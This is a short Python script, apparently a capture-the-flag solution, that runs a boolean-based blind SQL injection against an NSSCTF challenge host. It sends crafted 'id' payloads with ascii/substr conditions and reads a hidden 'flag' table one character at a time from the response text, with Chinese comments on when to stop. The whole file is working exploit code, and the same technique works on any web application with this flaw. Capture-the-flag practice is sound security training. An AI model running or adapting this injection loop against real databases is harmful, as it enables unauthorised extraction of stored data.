import requests

url = "http://node4.anna.nssctf.cn:26346"
flag = ""

for i in range(1, 60):
    found = False  # 标记当前位是否找到字符
    for c in range(32, 127):
        payload = f"if(ascii(substr((select(flag)from(flag)),{i},1))={c},1,2)"
        data = {"id": payload}
        r = requests.post(url, data=data).text

        if "Hello" in r:
            flag += chr(c)
            print(f"[+] flag: {flag}")
            found = True
            # 如果找到的是 '}'，说明 flag 结束
            if chr(c) == '}':
                print(f"\n[+] Final flag: {flag}")
                exit()
            break

    # 如果当前位没有找到任何字符，说明 flag 已结束
    if not found:
        print(f"\n[+] Final flag: {flag}")
        break